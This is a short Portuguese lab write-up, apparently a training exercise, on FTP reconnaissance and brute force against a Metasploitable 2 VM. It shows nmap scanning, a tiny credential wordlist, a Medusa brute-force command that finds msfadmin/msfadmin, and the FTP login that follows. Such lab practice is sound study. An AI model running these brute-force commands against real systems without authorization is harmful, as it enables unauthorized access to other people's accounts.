# FTP — Reconhecimento + Força Bruta

## 1. IPs das VMs

```bash
ip a
```

Kali (atacante): `192.168.56.102` · Metasploitable 2 (alvo): `192.168.56.101`

![ip a](ip%20a.png)

## 2. Conectividade

```bash
ping -c 3 192.168.56.101
```

```
3 packets transmitted, 3 received, 0% packet loss
```

![ping](ping.png)

## 3. Varredura de portas

```bash
nmap -sV -p 21,80,139,445 192.168.56.101
```

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

![nmap](nmap.png)

## 4. Wordlists

```bash
echo -e 'admin\nroot\nmsfadmin\nuser\nservice\n' > users.txt
echo -e '123456\npassword\nadmin\nroot\nmsfadmin\nqwerty\n' > pass.txt
cat users.txt pass.txt
```

![users e pass](users%20e%20pass.png)

## 5. Ataque

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6 | grep "ACCOUNT FOUND"
```

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![medusa](medusa.png)

## 6. Validação do acesso


![ftp login](ftp.png)
```bash
ftp 192.168.56.101
# Name: msfadmin / Password: msfadmin
ls
```

```
230 Login successful.
ftp> ls
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
226 Directory send OK.
```